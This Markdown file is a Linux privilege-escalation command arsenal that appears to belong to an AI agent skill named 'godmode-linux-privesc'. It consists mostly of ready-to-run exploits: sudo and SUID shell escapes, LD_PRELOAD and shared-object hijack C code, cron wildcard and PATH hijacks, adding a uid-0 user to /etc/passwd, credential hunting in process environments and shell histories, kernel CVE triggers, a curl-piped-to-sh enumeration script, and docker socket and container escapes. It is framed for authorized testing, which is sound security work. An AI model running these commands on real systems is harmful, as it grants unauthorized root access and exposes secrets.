# Linux Privesc Command Arsenal — `godmode-linux-privesc`

Full copy-paste command set for authorized local privilege escalation on Linux/Unix. Pick by the primitive you found during enumeration; each block notes when/why it works and what it leaves behind. `SKILL.md` carries the curated subset and the decision tree — this file is the long tail. **Verify every kernel CVE against the distro security tracker before firing; prefer config-based paths on production.**

Legend: `$ATTACKER` = your host/IP; replace paths/names as noted. `-p` on a shell preserves euid after a SUID exec.

---

## 1. Orientation & enumeration (quiet first)

```bash
# identity + fast facts
id; sudo -n -l 2>/dev/null; uname -a; cat /etc/os-release; cat /proc/version
hostname; ip a; cat /etc/hosts; w; last -n 20
# the config ladder, by hand (no dropped binary)
sudo -l 2>/dev/null                               # sudo rules — #1 quick win
find / -perm -4000 -type f 2>/dev/null            # SUID
find / -perm -2000 -type f 2>/dev/null            # SGID
getcap -r / 2>/dev/null                            # file capabilities
cat /etc/crontab; ls -la /etc/cron.d/ /etc/cron.*/ ; cat /var/spool/cron/crontabs/* 2>/dev/null
systemctl list-timers --all 2>/dev/null; find /etc/systemd /lib/systemd -writable 2>/dev/null
cat /etc/exports 2>/dev/null                       # NFS no_root_squash
mount; cat /proc/mounts | grep -v nosuid           # SUID-capable mounts
find / -writable -type d 2>/dev/null | grep -vE '^/proc|^/sys|^/run'
find / -writable ! -path '/proc/*' -type f 2>/dev/null | grep -vE '^/sys|^/dev'
ls -la /etc/passwd /etc/shadow /etc/sudoers        # writable auth files?
echo "$PATH"; env                                  # PATH hijack + env secrets

# automated (louder — drops a script / high syscall volume)
curl -fsSL https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh
./linpeas.sh -o system_information,procs_crons_timers_srvcs_sockets,software_information,interesting_files   # targeted sections
./LinEnum.sh -t ; ./lse.sh -l1 -i                  # alternatives if linpeas flagged
./linux-exploit-suggester.sh                       # kernel CVE hints — VERIFY before running

# watch root activity without being root (find writable-script-run-by-root)
./pspy64 -pf -i 1000                               # cmdline + file events, 1s poll
```

---

## 2. Sudo misconfiguration (GTFOBins — check first)

```bash
sudo -l                                            # read allowed binaries / NOPASSWD / env_keep
# --- direct GTFOBins "sudo" escapes (shell as root) ---
sudo find . -exec /bin/sh \; -quit
sudo vim -c ':!/bin/sh'                            # or :py3 import os;os.system("/bin/sh")
sudo awk 'BEGIN{system("/bin/sh")}'
sudo less /etc/profile                             # then type:  !/bin/sh
sudo man man                                       # then:  !/bin/sh
sudo env /bin/sh
sudo python3 -c 'import os;os.system("/bin/sh")'
sudo perl -e 'exec "/bin/sh";'
sudo ruby -e 'exec "/bin/sh"'
sudo node -e 'require("child_process").spawn("/bin/sh",{stdio:[0,1,2]})'
sudo gdb -nx -ex '!sh' -ex quit
sudo ftp                                           # then: !/bin/sh
sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
sudo zip /tmp/x.zip /etc/hosts -T -TT 'sh #'
sudo git -p help config                            # then: !/bin/sh   (or git -c core.pager)
sudo apt-get update -o APT::Update::Pre-Invoke::=/bin/sh
sudo systemctl                                     # pager:  !sh      (or ExecStart hijack)
sudo nmap --script=$(which sh)                     # legacy: nmap --interactive
# --- file read/write with a sudo'd tool (no shell) ---
sudo cat /etc/shadow; sudo cp /root/.ssh/id_rsa /tmp/k; sudo cp /etc/sudoers /tmp/s
# --- LD_PRELOAD / LD_LIBRARY_PATH when sudo -l shows env_keep+=LD_PRELOAD ---
cat > /tmp/x.c <<'EOF'
#include <stdlib.h>
#include <unistd.h>
void _init(){ unsetenv("LD_PRELOAD"); setgid(0); setuid(0); system("/bin/bash -p"); }
EOF
gcc -fPIC -shared -o /tmp/x.so /tmp/x.c -nostartfiles
sudo LD_PRELOAD=/tmp/x.so <any-allowed-binary>
# env_keep+=LD_LIBRARY_PATH variant: build a .so that exports a function the binary calls.
```

### Sudo version CVEs (check `sudo --version`)

```bash
sudo --version | head -1
# CVE-2021-3156 Baron Samedit (sudo < 1.9.5p2) — heap overflow, NO rule needed:
sudoedit -s '\' $(perl -e 'print "A" x 1000')     # 'malloc(): corrupted' / segfault = vulnerable
#   PoC: blasty/CVE-2021-3156 (build offset table for your libc) or worawit/CVE-2021-3156.
# CVE-2019-14287 — rule allows (ALL,!root):
sudo -u#-1 /bin/bash                               # -1 wraps to uid 0
sudo -u#4294967295 id
# CVE-2023-22809 sudoedit (sudo 1.8.0–1.9.12p1) — extra '--' in EDITOR edits any file:
EDITOR='vi -- /etc/sudoers' sudoedit /path/allowed_file   # add: youruser ALL=(ALL) NOPASSWD:ALL
```

---

## 3. SUID / SGID binaries (GTFOBins "suid")

```bash
find / -perm -4000 -type f 2>/dev/null; find / -perm -6000 -type f 2>/dev/null
# known-binary escapes (keep euid with -p where relevant):
./bash -p                                          # SUID bash (old systems)
./find . -exec /bin/sh -p \; -quit
./nmap --interactive                               # legacy; else --script
./vim.basic -c ':py3 import os; os.execl("/bin/sh","sh","-pc","reset; exec sh -p")'
./python3 -c 'import os; os.setuid(0); os.system("/bin/sh")'      # only if binary keeps setuid
./env /bin/sh -p
./cp --no-preserve=all /etc/shadow /tmp/sh ; ./cat /tmp/sh        # SUID cp/cat → read/write any file
H=$(openssl passwd -1 -salt xx 'LabPass123'); printf 'root2:%s:0:0::/root:/bin/bash\n' "$H" | ./tee -a /etc/passwd  # SUID tee: compute hash FIRST ($() will not expand inside single quotes)
./systemctl                                        # SUID systemctl → malicious unit (below)
# SUID systemctl → run as root:
cat >/tmp/r.service <<'EOF'
[Service]
Type=oneshot
ExecStart=/bin/sh -c "cp /bin/bash /tmp/rb; chmod +s /tmp/rb"
[Install]
WantedBy=multi-user.target
EOF
./systemctl link /tmp/r.service; ./systemctl enable --now /tmp/r.service; /tmp/rb -p
# --- custom / unknown SUID binary: reverse its calls ---
strings ./bin | less; ltrace -f ./bin 2>&1 | grep -E 'system|exec|popen|getenv'
strace -f ./bin 2>&1 | grep -E 'exec|open'         # look for relative-path calls (→ PATH hijack)
# if it calls another binary by relative name → section 6 PATH hijack
# if it runs system("service ...") → hijack 'service' on PATH
```

Shared-object hijack for a custom SUID that `dlopen`s a writable/missing `.so`:

```bash
cat > /tmp/hj.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
static void run(void) __attribute__((constructor));
void run(){ setuid(0); setgid(0); system("/bin/bash -p"); }
EOF
gcc -shared -fPIC -o /path/missing.so /tmp/hj.c; ./suidbin
```

---

## 4. File capabilities (`getcap`)

```bash
getcap -r / 2>/dev/null
# cap_setuid+ep on interpreters → root:
/usr/bin/python3 -c 'import os; os.setuid(0); os.system("/bin/sh")'
/usr/bin/python3.11 -c 'import os; os.setuid(0); os.execl("/bin/sh","sh")'
perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/sh";'
ruby -e 'Process::Sys.setuid(0); exec "/bin/sh"'
node -e 'process.setuid(0); require("child_process").execSync("/bin/sh",{stdio:"inherit"})'
php -r 'posix_setuid(0); system("/bin/sh");'
# cap_setuid on gdb:
gdb -nx -ex 'call (int)setuid(0)' -ex '!/bin/sh' -ex quit
# cap_dac_read_search (read any file) → exfil shadow / ssh keys:
/usr/bin/python3 -c 'print(open("/etc/shadow").read())'   # if python has cap_dac_read_search
# cap_dac_override (write any file) → overwrite /etc/passwd or a cron:
# openssl with cap_setuid:
openssl req ... # or use the GTFOBins openssl engine load for arbitrary code
# tar/rsync/tcpdump with cap_setuid+ep → run-as-root tricks (GTFOBins 'capabilities' tab)
```

---

## 5. Cron / systemd / timers writable by you, run as root

```bash
cat /etc/crontab; ls -la /etc/cron.d /etc/cron.hourly /etc/cron.daily
# (a) root cron runs a WORLD-WRITABLE script → append payload:
echo 'cp /bin/bash /tmp/rb && chmod 6755 /tmp/rb' >> /path/writable_script.sh
# wait for interval (pspy shows it), then:
/tmp/rb -p
# (b) wildcard injection (cron runs 'tar czf bak.tgz *' in a writable dir):
cd /writable/dir
echo 'cp /bin/bash /tmp/rb; chmod +s /tmp/rb' > shell.sh
touch -- '--checkpoint=1'; touch -- '--checkpoint-action=exec=sh shell.sh'   # tar wildcard
# rsync wildcard:  touch -- '-e sh shell.sh'
# (c) PATH-relative cron command + writable earlier PATH dir → section 6
# (d) writable root-run systemd unit / timer:
find /etc/systemd/system /lib/systemd/system -writable -name '*.service' 2>/dev/null
# edit ExecStart= to your payload, then (if allowed) systemctl daemon-reload && systemctl restart <u>
```

---

## 6. PATH hijacking (root program calls a binary by relative name)

```bash
# e.g. a SUID/root program runs system("ps") or system("service ...") with no absolute path
cd /tmp
cat > ps <<'EOF'
#!/bin/sh
cp /bin/bash /tmp/rb; chmod 6755 /tmp/rb
EOF
chmod +x ps; export PATH=/tmp:$PATH
# trigger the root program, then:
/tmp/rb -p
# find PATH-abusable calls:  ltrace -f ./target 2>&1 | grep -E 'system|exec'
```

---

## 7. NFS no_root_squash

```bash
cat /etc/exports                                   # look for: /share *(rw,no_root_squash)
showmount -e TARGET
# on a box where you ARE root (attacker VM / another client):
mkdir -p /mnt/nfs; mount -o rw,vers=3 TARGET:/share /mnt/nfs
cp /bin/bash /mnt/nfs/rootbash; chmod +s /mnt/nfs/rootbash
# back on the target as low-priv:
/share/rootbash -p
# alt: plant a setuid C payload compiled for the target arch.
```

---

## 8. Readable secrets, /etc/passwd write, backups

```bash
# writable /etc/passwd → add a uid-0 user:
openssl passwd -1 -salt xx pass123                 # → $1$xx$...
echo 'pwn:$1$xx$<hash>:0:0::/root:/bin/bash' >> /etc/passwd && su pwn
# writable /etc/shadow → replace root's hash with a known one.
# writable /etc/sudoers.d/ → drop 'pwn ALL=(ALL) NOPASSWD:ALL'.
# credential hunt:
grep -riIE 'password|passwd|secret|api[_-]?key|token|BEGIN (RSA|OPENSSH)' \
   /etc /opt /home /var/www /srv 2>/dev/null | head -50
find / -name 'id_rsa' -o -name 'id_ed25519' -o -name '*.pem' 2>/dev/null
cat /var/backups/* 2>/dev/null; ls -la /var/backups
cat ~/.bash_history /home/*/.bash_history 2>/dev/null | grep -iE 'ssh|mysql|psql|pass|curl'
cat ~/.*_history ~/.mysql_history ~/.psql_history 2>/dev/null
# other users' process env (DB passwords, tokens passed as args/env):
cat /proc/*/environ 2>/dev/null | tr '\0' '\n' | grep -iE 'pass|key|token|secret'
ps auxww | grep -iE 'pass|token|key'               # secrets on the command line
```

---

## 9. Kernel exploits (verify version + distro FIRST; approved window only)

These panic hosts if mismatched. Confirm against ubuntu.com/security, security-tracker.debian.org, access.redhat.com before running.

```bash
uname -r; ldd --version | head -1; cat /etc/os-release
sysctl kernel.unprivileged_userns_clone 2>/dev/null; cat /proc/sys/user/max_user_namespaces

# --- CVE-2021-4034 PwnKit (polkit pkexec, SUID, present 2009–2022) ---
ls -l /usr/bin/pkexec                               # SUID bit present?
# PoC: ly4k/PwnKit (single static binary) or berdav/CVE-2021-4034. Mitigation: chmod 0755 pkexec.

# --- CVE-2022-0847 DirtyPipe (kernel 5.8 → 5.16.11/5.15.25/5.10.102) ---
# PoC: AlexisAhmed/CVE-2022-0847-DirtyPipe-Exploits (SUID-hijack variant restores the binary).
# Prefer SUID-hijack over /etc/passwd overwrite to avoid corrupting auth.

# --- CVE-2023-4911 Looney Tunables (glibc >= 2.34, ld.so GLIBC_TUNABLES) ---
# PoC: leesh3288/CVE-2023-4911 (RIPT), or Qualys writeup offsets. Fedora 37/38, Ubuntu 22.04/23.04, Debian 12.

# --- CVE-2023-2640 / CVE-2023-32629 GameOver(lay) (Ubuntu OverlayFS only) ---
unshare -rm sh -c "mkdir l u w m && cp /u*/b*/p*3 l/;
  setcap cap_setuid+eip l/python3;mount -t overlay overlay -o rw,lowerdir=l,upperdir=u,workdir=w m && touch m/*;" \
  && u/python3 -c 'import os;os.setuid(0);os.system("id")'     # classic one-liner shape; see Wiz writeup

# --- CVE-2024-1086 nf_tables UAF/double-free (kernel 3.15 → 6.8, needs userns) ---
# PoC: Notselwyn/CVE-2024-1086 ("Flipping Pages"). Needs unprivileged_userns_clone=1 on most targets.

# --- CVE-2024-48990 needrestart (Ubuntu Server, needrestart < 3.8) ---
# Qualys PYTHONPATH LPE: needrestart runs python inspecting a process' env; plant a crafted
# python module dir and start a long-running python process so your PYTHONPATH is read as root
# when needrestart next runs (triggered by apt/package ops or cron). Chains CVE-2024-11003/10224.
dpkg -l needrestart 2>/dev/null; needrestart --version 2>/dev/null
# PoC family: Qualys advisory (qualys.com/needrestart). Mitigation: set $nrconf{interpscan}=0.

# kernel CVE matcher (hints only):
./linux-exploit-suggester.sh; ./les.sh --kernel $(uname -r)
```

---

## 10. Container → host escape primitives

```bash
# am I in a container, and how privileged?
cat /proc/1/cgroup; ls -la /.dockerenv 2>/dev/null; cat /proc/self/status | grep Cap
capsh --decode=$(grep CapEff /proc/self/status | awk '{print $2}')   # CAP_SYS_ADMIN? → privileged
# writable docker socket inside a container = host root:
ls -la /var/run/docker.sock && \
  docker -H unix:///var/run/docker.sock run -v /:/host -it --rm alpine chroot /host sh
# privileged container (CAP_SYS_ADMIN) → cgroup v1 release_agent escape:
#   mount -t cgroup -o rdma cgroup /tmp/c; echo 1 > /tmp/c/x/notify_on_release; ... (full seq in HackTricks)
# mount the host disk when /dev is accessible (privileged):
fdisk -l; mkdir /mnt/h; mount /dev/sda1 /mnt/h; chroot /mnt/h sh
# --- CVE-2024-21626 runc "Leaky Vessels" (runc < 1.1.12) ---
#   WORKDIR / process.cwd pointing at a leaked host fd (/proc/self/fd/N) escapes to host FS at container start.
#   Needs ability to build/run a crafted image. Fixed runc 1.1.12; also BuildKit CVE-2024-23651/23652/23653.
# Deeper container tradecraft (CVE-2019-5736 runc, CVE-2022-0492 cgroups) → container category skill.
```

---

## 11. Post-root: stabilize & prove (safe PoC)

```bash
id                                                 # prove uid=0 — primary evidence
cat /etc/shadow | head -1 > /tmp/proof_$(date +%s).txt   # or a planted canary, NOT customer data
# stabilize a shell:
python3 -c 'import pty;pty.spawn("/bin/bash")'; export TERM=xterm   # then Ctrl-Z; stty raw -echo; fg
# CLEAN UP (record each in the report):
rm -f /tmp/rb /tmp/x.so /tmp/x.c /tmp/*.service shell.sh   # remove planted payloads
# restore any file DirtyPipe modified; remove added users/sudoers lines; remove SUID shells.
```
